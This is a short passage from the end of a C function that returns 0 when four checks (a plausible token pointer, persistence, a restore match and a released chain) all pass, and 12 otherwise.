              post_chain_released, port_count);
  return token_pointer_plausible && persisted && restore_match &&
                 post_chain_released
             ? 0
             : 12;
}
